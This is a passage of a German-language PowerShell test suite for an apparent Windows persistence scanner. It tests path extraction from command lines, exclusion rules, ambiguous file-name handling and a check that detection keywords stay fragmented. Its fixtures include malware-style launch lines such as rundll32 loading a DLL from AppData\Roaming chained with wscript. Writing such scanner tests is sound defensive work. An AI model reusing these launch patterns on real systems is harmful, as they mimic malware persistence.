    Assert-WaechterEnthaelt $wurzeln $roam.TrimEnd([char]'\') 'AppData Roaming'
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'lib\Common.ps1 nennt Stichwoerter nur als Bruchstuecke im Woerterbuch' -Skript {
    $datei = [System.IO.Path]::Combine((Get-WaechterPfad -Art Lib), 'Common.ps1')
    $z = [System.IO.File]::ReadAllLines($datei)
    $von = -1; $bis = -1
    for ($i = 0; $i -lt $z.Length; $i++) {
        if ($von -lt 0 -and $z[$i].StartsWith('$script:WaechterStichwort = @{}', [System.StringComparison]::Ordinal)) { $von = $i }
        if ($von -ge 0 -and $bis -lt 0 -and $z[$i].IndexOf('$script:WaechterStichwort[$eintrag[0]]', [System.StringComparison]::Ordinal) -ge 0) { $bis = $i }
    }
    Assert-WaechterWahr ($von -ge 0 -and $bis -gt $von) ('Woerterbuch-Block: Zeilen ' + ($von + 1) + '-' + ($bis + 1))
    $erlaubt = [System.Collections.Generic.HashSet[string]]::new([string[]]@('PS', 'PSKern', 'Skriptblock', 'Dekod', 'OhneProfKurz'), [System.StringComparer]::OrdinalIgnoreCase)
    $block = ($z[$von..$bis] -join "`n")
    $stellen = [System.Collections.Generic.List[string]]::new()
    foreach ($s in @($script:WaechterStichwort.Keys | Sort-Object)) {
        $wort = [string]$script:WaechterStichwort[$s]
        if ($block.IndexOf($wort, [System.StringComparison]::OrdinalIgnoreCase) -ge 0) { $stellen.Add($s + ':Block') }
        if ($erlaubt.Contains($s)) { continue }
        for ($i = 0; $i -lt $z.Length; $i++) {
            if ($i -ge $von -and $i -le $bis) { continue }
            if ($z[$i].IndexOf($wort, [System.StringComparison]::OrdinalIgnoreCase) -ge 0) { $stellen.Add($s + ':' + ($i + 1)); break }
        }
    }
    Assert-WaechterGleich 0 $stellen.Count ('Stichwort im Klartext (Schluessel:Zeile): ' + ($stellen -join ', '))
}

Register-WaechterTest -Gruppe 'Common' -Name 'Ausschluesse: eigene Dateien, Daten-Unterordner, -Ausschluesse' -Skript {
    $basis = Get-WaechterPfad -Art Basis
    $kopien = Join-Path (Split-Path -Parent $basis) 'Sicherungskopien'
    try {
        foreach ($rel in @('Waechter.ps1', 'Start-Waechter.cmd', 'lib\Common.ps1', 'modules\Persistenz.ps1', 'modules\Bericht.ps1')) {
            Assert-WaechterWahr (Test-WaechterAusgeschlossen (Join-Path $basis $rel)) ('eigene Datei: ' + $rel)
        }
        Assert-WaechterWahr (Test-WaechterAusgeschlossen (Join-Path $basis 'lib\..\lib\Common.ps1')) 'eigene Datei, Pfad mit ..'
        Assert-WaechterEnthaelt (Get-WaechterEigeneDateien) (Join-Path $basis 'Waechter.ps1') 'Get-WaechterEigeneDateien'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen (Join-Path $basis 'lib\Unbekannt.ps1')) 'unbekannte Datei in lib'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen (Join-Path $basis 'modules\Zusatz.ps1')) 'unbekannte Datei in modules'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen (Join-Path $basis 'Waechter.ps1.bak')) 'aehnlicher Name'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen (Join-Path $kopien 'x.reg')) 'Sicherungskopien ohne -Ausschluesse'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen 'D:\Irgendwo\Sicherungskopien\a.txt') 'Ordnername allein'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen 'C:\Users\Public\x.exe') 'normaler Pfad'
        $uebernommen = @(Set-WaechterAusschluesse -Pfade @(($kopien + '\'), 'relativ\Ordner', 'C:\WaechterTest\A|C:\WaechterTest\B'))
        Assert-WaechterGleich 3 $uebernommen.Count ('uebernommen: ' + ($uebernommen -join ', '))
        Assert-WaechterWahr (Test-WaechterAusgeschlossen (Join-Path $kopien 'x.reg')) 'Sicherungskopien mit -Ausschluesse'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen $kopien) 'Ausschlussordner selbst'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen ($kopien + '-Kopie\x.reg')) 'kein Praefix-Treffer'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen 'c:\waechtertest\b\datei.txt') 'Gross/Klein egal, Teil einer |-Liste'
        $k = New-WaechterKontext -Modus Scan -KeineFragen -DatenOrdner (Join-Path $basis 'tests\fixtures\nicht-angelegt') -Ausschluesse @('C:\WaechterTest\K')
        Assert-WaechterEnthaelt $k.Ausschlusspfade 'C:\WaechterTest\K' 'Kontext.Ausschlusspfade'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen (Join-Path $kopien 'x.reg')) 'neuer Kontext setzt die Ausschluesse neu'
        Set-WaechterDatenOrdner -Pfad 'C:\WaechterTest\Daten'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen 'C:\WaechterTest\Daten\Berichte\Bericht_x.json') 'Berichte'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen 'C:\WaechterTest\Daten\Quarantaene\Sicherungen\s-1\a.ps1') 'Quarantaene'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen 'C:\WaechterTest\Daten\einstellungen.json') 'anderes im Datenordner'
        $fix = Join-Path $basis 'tests\fixtures\x\a.ps1'
        $testdatei = Join-Path $basis 'tests\Test-Common.ps1'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen $fix) 'Testmodus: fixtures scanbar'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen $testdatei) 'Testmodus: tests\ ausgeschlossen'
        Set-WaechterTestModus -Aus
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen $fix) 'ohne Testmodus: fixtures werden gescannt'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen $testdatei) 'ohne Testmodus: tests\ wird gescannt'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen (Join-Path $basis 'lib\Common.ps1')) 'ohne Testmodus: eigene Datei bleibt ausgeschlossen'
    } finally {
        Set-WaechterTestModus
        [void](Set-WaechterAusschluesse -Pfade @())
        Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehlszeilen: Programmpfad und referenzierte Dateien' -Skript {
    $win = [Environment]::GetFolderPath([Environment+SpecialFolder]::Windows)
    $sys = [System.IO.Path]::Combine($win, 'System32')
    Assert-WaechterGleich ([System.IO.Path]::Combine($sys, 'rundll32.exe')) (Get-WaechterPfadAusBefehl 'rundll32.exe C:\x\y.dll,Start') 'rundll32 ohne Pfad'
    $roh = '"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile'
    Assert-WaechterGleich ([System.IO.Path]::Combine($sys, 'WindowsPowerShell\v1.0\powershell.exe')) (Get-WaechterPfadAusBefehl ([string](Expand-WaechterUmgebung -Text $roh).Text)) 'in Anfuehrungszeichen, an der Quelle ersetzt'
    Assert-WaechterGleichExakt '%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe' (Get-WaechterPfadAusBefehl $roh) 'ohne Ersetzung an der Quelle: Text'
    Assert-WaechterGleich ([System.IO.Path]::Combine($win, 'explorer.exe')) (Get-WaechterPfadAusBefehl 'explorer.exe') 'nackter Name'
    $pfade = Get-WaechterPfadeAusBefehl 'rundll32.exe C:\Users\x\AppData\Roaming\a.dll,Start & wscript.exe "C:\Users\x\t.vbs"'
    Assert-WaechterEnthaelt $pfade 'C:\Users\x\AppData\Roaming\a.dll' 'DLL'
    Assert-WaechterEnthaelt $pfade 'C:\Users\x\t.vbs' 'VBS'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Befehlszeilen: Pfadende aus dem Text, nie an einer Wortgrenze; Tab trennt wie das Leerzeichen' -Skript {
    $w = 'C:\WaechterTest'
    $nb = [string][char]0xA0
    $tab = [string][char]9
    $faelle = @(
        @{ Befehl = ('rundll32.exe "' + $w + '\a.dll.x",Start'); Erwartet = @(($w + '\a.dll.x')) }
        @{ Befehl = ('rundll32.exe ' + $w + '\a.dll-x,Start'); Erwartet = @(($w + '\a.dll-x')) }
        @{ Befehl = ('rundll32.exe ' + $w + '\a.dll(1),Start'); Erwartet = @(($w + '\a.dll(1)')) }
        @{ Befehl = ('regsvr32.exe /s "' + $w + '\a.dll.x"'); Erwartet = @(($w + '\a.dll.x')) }
        @{ Befehl = ('rundll32.exe' + $tab + $w + '\a.dll' + $tab + ',Start'); Erwartet = @(($w + '\a.dll')) }
        @{ Befehl = ('rundll32.exe ' + $w + '\Ordner' + $tab + $w + '\b.dll,Start'); Erwartet = @(($w + '\b.dll')) }
        @{ Befehl = ('cmd.exe /c "' + $w + '\a.bat arg1"'); Erwartet = @(($w + '\a.bat arg1'), ($w + '\a.bat')) }
        @{ Befehl = ('x.exe ' + $w + '\a.dll;' + $w + '\b.dll|' + $w + '\c.dll&' + $w + '\d.dll<' + $w + '\e.txt>' + $w + '\f.txt,' + $w + '\g.dat')
           Erwartet = @(($w + '\a.dll'), ($w + '\b.dll'), ($w + '\c.dll'), ($w + '\d.dll'), ($w + '\e.txt'), ($w + '\f.txt'), ($w + '\g.dat')) }
        @{ Befehl = ('powershell.exe -File ''' + $w + '\s.ps1.x'''); Erwartet = @(($w + '\s.ps1.x')) }
        @{ Befehl = ('x.exe "' + $w + '\a.dll "'); Erwartet = @(($w + '\a.dll')) }
        @{ Befehl = ('x.exe "\\?\' + $w + '\a.dll "'); Erwartet = @(('\\?\' + $w + '\a.dll ')) }
        @{ Befehl = ('x.exe \\?\' + $w + '\a.dll /y'); Erwartet = @(($w + '\a.dll')) }
        @{ Befehl = ('x.exe ' + $w + '\a.dll. /y'); Erwartet = @(($w + '\a.dll.')) }
        @{ Befehl = ('powershell.exe -c "& ' + $w + '\s.ps1' + $nb + '-x"'); Erwartet = @(($w + '\s.ps1' + $nb + '-x'), ($w + '\s.ps1')) }
    )
    foreach ($f in $faelle) {
        $ist = @(Get-WaechterPfadeAusBefehl $f.Befehl)
        Assert-WaechterGleichExakt (ConvertTo-WaechterAnzeigeText (@($f.Erwartet) -join ' | ')) (ConvertTo-WaechterAnzeigeText ($ist -join ' | ')) ('Pfade aus [' + (ConvertTo-WaechterAnzeigeText $f.Befehl) + ']')
    }
    Assert-WaechterGleichExakt 'Mehrdeutig' (Get-WaechterNetzwerkPruefung -Pfad ($w + '\a.dll.')).Art 'a.dll. ist mehrdeutig'

    $ordner = New-WaechterTestOrdner 'befehl-tab'
    try {
        $exe = $ordner + '\a.exe'
        [System.IO.File]::WriteAllText($exe, 'Write-Output test')
        Assert-WaechterGleichExakt $exe (Get-WaechterPfadAusBefehl ($exe + $tab + '/x')) 'Tab nach dem Programm'
        Assert-WaechterGleichExakt $exe (Get-WaechterPfadAusBefehl ($exe + $tab + $tab + ' /x')) 'mehrere Tabs und Leerzeichen'
        Assert-WaechterGleichExakt $exe (Get-WaechterPfadAusBefehl ($tab + $exe + $tab)) 'Tab am Rand'
        $unter = $ordner + '\Mein Ordner'
        [void][System.IO.Directory]::CreateDirectory($unter)
        $exe2 = $unter + '\b.exe'
        [System.IO.File]::WriteAllText($exe2, 'Write-Output test')
        Assert-WaechterGleichExakt $exe2 (Get-WaechterPfadAusBefehl ($exe2 + $tab + '/x')) 'Leerzeichen im Ordner, Tab danach'
        $fehlt = $ordner + '\fehlt.exe'
        Assert-WaechterGleichExakt $fehlt (Get-WaechterPfadAusBefehl ($fehlt + $tab + '/x')) 'fehlendes Programm: Text bis zum Tab (nicht "Ziel fehlt")'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Apostroph und Sonderleerzeichen am Namensende: Pfade nie gekuerzt' -Skript {
    $ordner = New-WaechterTestOrdner 'apostroph'
    try {
        $ap = [string][char]39
        $nb = [string][char]0xA0
        $sha = { param([string]$Text) $h = [System.Security.Cryptography.SHA256]::Create(); try { (($h.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($Text)) | ForEach-Object { $_.ToString('x2') }) -join '') } finally { $h.Dispose() } }
        $h = Join-Path $ordner 'h.txt'
        $hAp = $h + $ap
        [System.IO.File]::WriteAllText($h, 'Write-Output test ohne')
        [System.IO.File]::WriteAllText($hAp, 'Write-Output test mit')
        $np = Get-WaechterNetzwerkPruefung -Pfad $hAp
        Assert-WaechterWahr ($np.Ok -and $np.Existiert) ('Pruefung ok: ' + $np.Grund)
        Assert-WaechterGleichExakt $hAp $np.Normiert 'Normiert behaelt den Apostroph'
        Assert-WaechterGleichExakt 'Write-Output test mit' (Read-WaechterTextDatei -Pfad $hAp).Text 'Inhalt der Datei mit Apostroph'
        Assert-WaechterGleichExakt (& $sha 'Write-Output test mit') (Get-WaechterDateiHash -Pfad $hAp) 'Hash der Datei mit Apostroph'
        Assert-WaechterGleichExakt (& $sha 'Write-Output test ohne') (Get-WaechterDateiHash -Pfad $h) 'Hash des Nachbarn'
        Assert-WaechterGleichExakt $hAp (ConvertTo-WaechterNormPfad $hAp) 'NormPfad behaelt den Apostroph'
        Assert-WaechterGleichExakt ($hAp + $ap) (Get-WaechterNetzwerkPruefung -Pfad ($hAp + $ap)).Normiert 'zwei Apostrophe bleiben'
        foreach ($c in @(0x2018, 0x2019, 0x201A, 0x201B)) {
            $t = $h + [string][char]$c
            Assert-WaechterGleichExakt $t (Get-WaechterNetzwerkPruefung -Pfad $t).Normiert ('U+{0:X4} am Ende bleibt' -f $c)
        }
        $vorn = Get-WaechterNetzwerkPruefung -Pfad ($ap + $h + $ap)
        Assert-WaechterWahr (-not $vorn.Ok -and -not $vorn.Pruefbar) 'Apostroph am Anfang: nicht pruefbar'
        Assert-WaechterGleich $null (Get-WaechterDateiHash -Pfad ($ap + $h + $ap)) 'Apostroph am Anfang: kein Hash'

        $upd = Join-Path $ordner 'upd.exe'
        $updAp = $upd + $ap
        [System.IO.File]::Copy((Join-Path $env:SystemRoot 'System32\notepad.exe'), $upd)
        Assert-WaechterGleichExakt $updAp (Get-WaechterPfadAusBefehl ('"' + $updAp + '" /x')) 'in Anfuehrungszeichen (Datei fehlt noch): Text mit Apostroph'
        Assert-WaechterGleichExakt $updAp (Get-WaechterPfadAusBefehl ($updAp + ' /x')) 'ohne Anfuehrungszeichen (Datei fehlt noch)'
        [System.IO.File]::WriteAllText($updAp, 'Write-Output test')
        Assert-WaechterGleichExakt $updAp (Get-WaechterPfadAusBefehl ('"' + $updAp + '" /x')) 'in Anfuehrungszeichen: upd.exe mit Apostroph'
        Assert-WaechterGleichExakt $updAp (Get-WaechterPfadAusBefehl ($updAp + ' /x')) 'ohne Anfuehrungszeichen: upd.exe mit Apostroph'
        Assert-WaechterGleichExakt $updAp (Resolve-WaechterProgrammPfad $updAp -NurWennExistiert) 'Resolve: upd.exe mit Apostroph'
        $pfade = @(Get-WaechterPfadeAusBefehl ('"' + $updAp + '" /x'))
        Assert-WaechterGleich 1 $pfade.Count 'genau ein referenzierter Pfad'
        Assert-WaechterGleichExakt $updAp $pfade[0] 'referenzierter Pfad mit Apostroph'
        Assert-WaechterGleichExakt 'KeinPE' (Get-WaechterSignatur -Pfad $updAp).Status 'Signatur: die Datei mit Apostroph ist kein PE (nicht der Nachbar)'
        Assert-WaechterFalsch ([string]::Equals('KeinPE', (Get-WaechterSignatur -Pfad $upd).Status, [System.StringComparison]::Ordinal)) 'Nachbar upd.exe ist ein PE'
        $ps1 = Join-Path $ordner 's.ps1'
        $pfade = @(Get-WaechterPfadeAusBefehl ('powershell.exe -File ' + $ap + $ps1 + $ap))
        Assert-WaechterGleich 1 $pfade.Count 'Paar: ein Pfad'
        Assert-WaechterGleichExakt $ps1 $pfade[0] 'Paar: Pfad ohne die Anfuehrungszeichen'

        $nameAp = Join-Path $ordner ('name' + $ap)
        [void][System.IO.Directory]::CreateDirectory($nameAp)
        $np = Get-WaechterNetzwerkPruefung -Pfad $nameAp
        Assert-WaechterWahr ($np.Ok -and $np.Existiert) 'Ordner mit Apostroph existiert'
        Assert-WaechterGleichExakt $nameAp $np.Normiert 'Ordner: Normiert behaelt den Apostroph'
        Assert-WaechterGleichExakt $nameAp (Get-WaechterNetzwerkPruefung -Pfad ($nameAp + '\')).Normiert 'Ordner mit Trenner am Ende'
        Assert-WaechterGleich $null (Get-WaechterUmleitung -Pfad $nameAp) 'keine Umleitung'

        $n = Join-Path $ordner 'n.txt'
        [System.IO.File]::WriteAllText($n, 'Write-Output test ohne')
        $nNb = $n + $nb
        $np = Get-WaechterNetzwerkPruefung -Pfad $nNb
        Assert-WaechterFalsch $np.Ok 'U+00A0 am Ende: nicht eindeutig'
        Assert-WaechterGleich $null (Get-WaechterDateiHash -Pfad $nNb) 'U+00A0 am Ende: kein Hash des Nachbarn'
        Assert-WaechterWahr (Read-WaechterTextDatei -Pfad $nNb).NichtGeprueft 'U+00A0 am Ende: Inhalt nicht gelesen'
        Assert-WaechterGleichExakt $nNb (ConvertTo-WaechterNormPfad $nNb) 'NormPfad behaelt U+00A0'
        Assert-WaechterGleich $null (ConvertTo-WaechterSicheresZiel $nNb) 'kein sicheres Ziel mit U+00A0 am Ende'
        Assert-WaechterFalsch (Get-WaechterNetzwerkPruefung -Pfad ($ordner + '\x' + $nb + '\')).Ok 'letzter Ordner mit U+00A0: nicht eindeutig'
        $np = Get-WaechterNetzwerkPruefung -Pfad ($ordner + '\x' + $nb + '\y.txt')
        Assert-WaechterWahr ((-not $np.Ok) -and [string]::Equals([string]$np.Art, 'Mehrdeutig', [System.StringComparison]::Ordinal)) 'U+00A0 in der Mitte: mehrdeutig'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen -Pfad ('C:\WaechterTest\aus' + $nb) -Ausschlusspfade @('C:\WaechterTest\aus')) 'Ausschluss: Ordner mit U+00A0 ist ein anderer'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen -Pfad 'C:\WaechterTest\aus ' -Ausschlusspfade @('C:\WaechterTest\aus')) 'Ausschluss: ASCII-Leerzeichen wird weiter entfernt'
        Assert-WaechterGleichExakt ('Software\WaechterTest\Run' + $nb) (Split-WaechterRegPfad ('HKCU:\Software\WaechterTest\Run' + $nb)).Unterpfad 'Registry: U+00A0 am Ende bleibt'
        Assert-WaechterGleichExakt ('C:\x' + $nb) (@(Split-WaechterListe @('C:\x' + $nb + ' | D:\y'))[0]) 'Liste: U+00A0 bleibt, Leerzeichen nicht'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Mehrdeutige Namen: nie die Datei, nie den Nachbarn pruefen' -Skript {
    $ordner = New-WaechterTestOrdner 'mehrdeutig'
    $o = [System.StringComparison]::Ordinal
    $nb = [string][char]0xA0
    $nel = [string][char]0x85
    $x = '\\?\' + $ordner
    $sperren = [System.Collections.Generic.List[System.IDisposable]]::new()
    try {
        $upd = $ordner + '\upd.exe'
        [System.IO.File]::Copy((Join-Path ([Environment]::SystemDirectory) 'notepad.exe'), $upd)
        $t = $ordner + '\t.txt'
        [System.IO.File]::WriteAllText($t, 'Write-Output test ohne')
        $dateiNamen = @(('upd.exe' + $nb), ('upd.exe' + $nel), 'upd.exe.', 'upd.exe ', ('t.txt' + $nb + '.'), ('t.txt' + $nb + ' .'))
        foreach ($n in $dateiNamen) { [System.IO.File]::WriteAllText($x + '\' + $n, 'Write-Output test mit') }
        $faelle = @(
            @{ Pfad = ($upd + $nb); Zeichen = 'U+00A0 (geschuetztes Leerzeichen)' }
            @{ Pfad = ($upd + $nel); Zeichen = 'U+0085 (Zeilenende NEL)' }
            @{ Pfad = ('\\?\' + $upd + '.'); Zeichen = 'U+002E (Punkt)' }
            @{ Pfad = ('\\?\' + $upd + ' '); Zeichen = 'U+0020 (Leerzeichen)' }
            @{ Pfad = ($upd + '.'); Zeichen = 'U+002E (Punkt)' }
            @{ Pfad = ($t + $nb + '.'); Zeichen = 'U+002E (Punkt)' }
            @{ Pfad = ($t + $nb + ' .'); Zeichen = 'U+002E (Punkt)' }
        )
        $sperren.Add([System.IO.File]::Open($upd, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::None))
        $sperren.Add([System.IO.File]::Open($t, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::None))
        $zaehler = @{ Attribute = 0; Link = 0 }
        & {
            function Get-WaechterPfadAttribute { param([string]$Pfad) $zaehler.Attribute++; return $null }
            function Get-WaechterLinkDaten { param([string]$Pfad) $zaehler.Link++; return [pscustomobject]@{ Pfad = $Pfad; IstLink = $false; Typ = $null; Ziel = $null; Fehler = $null } }
            for ($i = 0; $i -lt $faelle.Count; $i++) {
                $p = $faelle[$i].Pfad
                $fall = 'Fall ' + $i + ' (' + $faelle[$i].Zeichen + ')'
                $np = Get-WaechterNetzwerkPruefung -Pfad $p
                Assert-WaechterWahr (-not $np.Ok -and -not $np.Pruefbar -and -not $np.IstNetzwerk) ($fall + ': nicht pruefbar')
                Assert-WaechterGleichExakt 'Mehrdeutig' $np.Art ($fall + ': Art')
                Assert-WaechterGleichExakt (Get-WaechterMehrdeutigText ('endet auf ' + $faelle[$i].Zeichen)) $np.Grund ($fall + ': Grund')
                Assert-WaechterWahr ($np.Grund.StartsWith($script:WaechterNichtPruefbarGrund, $o)) ($fall + ': Grund beginnt mit dem festen Text')
                Assert-WaechterWahr ($np.Grund.IndexOfAny($script:WaechterNetEndZeichen) -lt 0) ($fall + ': Zeichen nie roh im Grund')
                $sig = Get-WaechterSignatur -Pfad $p
                Assert-WaechterGleichExakt 'NichtGeprueft' $sig.Status ($fall + ': Signatur')
                Assert-WaechterGleichExakt $np.Grund $sig.Grund ($fall + ': Signatur-Grund')
                $pe = Get-WaechterPEInfo -Pfad $p
                Assert-WaechterWahr ($pe.NichtGeprueft -and -not $pe.HatMZ -and -not $pe.IstPE) ($fall + ': PE-Kopf nicht gelesen')
                $rt = Read-WaechterTextDatei -Pfad $p
                Assert-WaechterWahr ($rt.NichtGeprueft -and $null -eq $rt.Text) ($fall + ': Inhalt nicht gelesen')
                Assert-WaechterGleich $null (Get-WaechterDateiHash -Pfad $p) ($fall + ': kein Hash')
                Assert-WaechterGleich $null (ConvertTo-WaechterSicheresZiel $p) ($fall + ': kein Schreibziel')
                Assert-WaechterGleichExakt $p (ConvertTo-WaechterNormPfad $p) ($fall + ': NormPfad laesst den Text')
                Assert-WaechterGleichExakt $p (Get-WaechterPfadAusBefehl ('"' + $p + '" /x')) ($fall + ': Programm ist der Text, nie der Nachbar')
                Assert-WaechterGleich $null (Resolve-WaechterProgrammPfad $p -NurWennExistiert) ($fall + ': Resolve -NurWennExistiert')
            }
            foreach ($rel in @('upd.exe', 'unter\upd.exe', 'C:upd.exe')) {
                Assert-WaechterGleichExakt 'Ungueltig' (Get-WaechterNetzwerkPruefung -Pfad $rel).Art ('relativ ' + $rel + ': Art')
                Assert-WaechterGleichExakt 'NichtGefunden' (Get-WaechterSignatur -Pfad $rel).Status ('relativ ' + $rel + ': Signatur')
                $pe = Get-WaechterPEInfo -Pfad $rel
                Assert-WaechterWahr (-not $pe.NichtGeprueft -and [string]::Equals($pe.Fehler, $script:WaechterKeinPfadText, $o)) ('relativ ' + $rel + ': PEInfo')
                $rt = Read-WaechterTextDatei -Pfad $rel
                Assert-WaechterWahr (-not $rt.NichtGeprueft -and [string]::Equals($rt.Fehler, $script:WaechterKeinPfadText, $o)) ('relativ ' + $rel + ': Text')
                Assert-WaechterGleich $null (Get-WaechterDateiHash -Pfad $rel) ('relativ ' + $rel + ': Hash')
            }
        }
        Assert-WaechterGleich 0 $zaehler.Attribute 'keine Attribute gelesen'
        Assert-WaechterGleich 0 $zaehler.Link 'keine Link-Daten gelesen'
        foreach ($s in $sperren) { $s.Dispose() }
        $sperren.Clear()
        Assert-WaechterGleichExakt $upd (Resolve-WaechterProgrammPfad ('\\?\' + $upd) -NurWennExistiert) 'exakt und eindeutig: upd.exe'
        Assert-WaechterGleichExakt $upd (Get-WaechterPfadAusBefehl ('\\?\' + $upd + ' /x')) 'exakt ohne Anfuehrungszeichen'
        Assert-WaechterGleichExakt $upd (Get-WaechterPfadAusBefehl ('"\\?\' + $upd + '" /x')) 'exakt in Anfuehrungszeichen'
        Assert-WaechterGleichExakt 'Write-Output test ohne' (Read-WaechterTextDatei -Pfad $t).Text 'Nachbar t.txt selbst bleibt lesbar'

        $tabelle = @(
            @{ Pfad = 'C:\WaechterTest\a..\f.txt'; Grund = 'ein Ordner auf dem Weg endet auf U+002E (Punkt)' }
            @{ Pfad = 'C:\WaechterTest\a.\f.txt'; Grund = 'ein Ordner auf dem Weg endet auf U+002E (Punkt)' }
            @{ Pfad = 'C:\WaechterTest\a .\f.txt'; Grund = 'ein Ordner auf dem Weg endet auf U+002E (Punkt)' }
            @{ Pfad = 'C:\WaechterTest\a \f.txt'; Grund = 'ein Ordner auf dem Weg endet auf U+0020 (Leerzeichen)' }
            @{ Pfad = ('C:\WaechterTest\a' + $nel + '\f.txt'); Grund = 'ein Ordner auf dem Weg endet auf U+0085 (Zeilenende NEL)' }
            @{ Pfad = '\\?\C:\WaechterTest\a \f.txt'; Grund = 'ein Ordner auf dem Weg endet auf U+0020 (Leerzeichen)' }
            @{ Pfad = 'C:\WaechterTest\a.b\f.txt'; Grund = $null; Ergebnis = 'C:\WaechterTest\a.b\f.txt' }
            @{ Pfad = 'C:\WaechterTest\a b\f.txt'; Grund = $null; Ergebnis = 'C:\WaechterTest\a b\f.txt' }
            @{ Pfad = 'C:\WaechterTest\a \'; Grund = 'endet auf U+0020 (Leerzeichen)' }
            @{ Pfad = ('C:\WaechterTest\a' + $nb + '\'); Grund = 'endet auf U+00A0 (geschuetztes Leerzeichen)' }
            @{ Pfad = ('C:\WaechterTest\a' + $nb + '\f.txt'); Grund = 'ein Ordner auf dem Weg endet auf U+00A0 (geschuetztes Leerzeichen)' }
            @{ Pfad = 'C:\WaechterTest\proj.'; Grund = 'endet auf U+002E (Punkt)' }
            @{ Pfad = 'C:\WaechterTest\proj..'; Grund = 'endet auf U+002E (Punkt)' }
            @{ Pfad = 'C:\WaechterTest\.\b\..\proj'; Grund = $null; Ergebnis = 'C:\WaechterTest\proj' }
            @{ Pfad = 'C:\WaechterTest\proj '; Grund = $null; Ergebnis = 'C:\WaechterTest\proj' }
            @{ Pfad = '\\?\C:\WaechterTest\proj'; Grund = $null; Ergebnis = 'C:\WaechterTest\proj' }
            @{ Pfad = '\\?\C:\WaechterTest\.\a'; Grund = 'exakte Schreibweise mit leerem Bestandteil, . oder ..' }
            @{ Pfad = '\\?\C:\WaechterTest\\a'; Grund = 'exakte Schreibweise mit leerem Bestandteil, . oder ..' }
            @{ Pfad = '\\?\C:\WaechterTest/a'; Grund = 'exakte Schreibweise mit U+002F (Schraegstrich)' }
            @{ Pfad = '\\?\C:\WaechterTest\proj '; Grund = 'endet auf U+0020 (Leerzeichen)' }
            @{ Pfad = '"\\?\C:\WaechterTest\proj " '; Grund = 'endet auf U+0020 (Leerzeichen)' }
            @{ Pfad = ('C:\WaechterTest\a' + [string][char]0xF8FF); Grund = 'enthaelt U+F8FF (privates Zeichen)' }
            @{ Pfad = 'C:\WaechterTest\a.txt:strom'; Grund = 'enthaelt U+003A (Doppelpunkt)' }
        )
        foreach ($e in $tabelle) {
            $z = Split-WaechterLokalPfad $e.Pfad -MitGrund
            $name = 'Split [' + (ConvertTo-WaechterAnzeigeText $e.Pfad) + ']'
            Assert-WaechterWahr ($null -ne $z) ($name + ': absoluter lokaler Pfad')
            if ($null -eq $e.Grund) {
                Assert-WaechterGleich $null $z.Mehrdeutig ($name + ': eindeutig')
                Assert-WaechterGleichExakt $e.Ergebnis $z.Pfad ($name + ': Pfad')
                Assert-WaechterGleichExakt $e.Ergebnis (Split-WaechterLokalPfad $e.Pfad).Pfad ($name + ': ohne -MitGrund')
            } else {
                Assert-WaechterGleichExakt $e.Grund $z.Mehrdeutig ($name + ': Grund')
                Assert-WaechterWahr ($null -eq $z.Teile -and $null -eq $z.Pfad) ($name + ': keine Teile')
                Assert-WaechterGleich $null (Split-WaechterLokalPfad $e.Pfad) ($name + ': ohne -MitGrund $null')
            }
        }
        Assert-WaechterGleich $null (Split-WaechterLokalPfad 'unter\a.' -MitGrund) 'relativ bleibt $null (Art Ungueltig)'
        $zr = Split-WaechterLokalPfad 'C:\WaechterTest\proj ' -MitGrund -Roh
        Assert-WaechterGleichExakt 'endet auf U+0020 (Leerzeichen)' $zr.Mehrdeutig '-Roh: Leerzeichen am Ende gehoert zum Namen'
        Assert-WaechterWahr (-not $zr.Exakt -and [string]::Equals($zr.Rest, 'WaechterTest\proj ', $o)) '-Roh: Rest ist der Rohtext nach der Wurzel'
        Assert-WaechterGleich $null (Split-WaechterLokalPfad '"C:\WaechterTest\proj" ' -MitGrund -Roh).Mehrdeutig '-Roh: umschliessendes Anfuehrungszeichen faellt weg'
        Assert-WaechterGleichExakt 'endet auf U+0020 (Leerzeichen)' (Split-WaechterLokalPfad '"C:\WaechterTest\proj "' -MitGrund -Roh).Mehrdeutig '-Roh: Leerzeichen in Anfuehrungszeichen bleibt'
        $zr = Split-WaechterLokalPfad '\\?\C:\WaechterTest\proj ' -MitGrund -Roh
        Assert-WaechterWahr ($zr.Exakt -and [string]::Equals($zr.Rest, 'WaechterTest\proj ', $o) -and [string]::Equals($zr.Wurzel, 'C:\', $o)) '-Roh exakt: Wurzel und Rest'

        if ($ordner -cmatch '^[A-Za-z]:\\[A-Za-z0-9 _.\\-]+\z') {
            $reste = @('a.', 'a..', 'a. .', 'a .', 'a ', 'a. ', 'a..\f.txt', 'a.\f.txt', 'a .\f.txt', 'a \f.txt', 'a. \f.txt', '.a.\f.txt', 'a...\f.txt', 'b\..\a', '.\a')
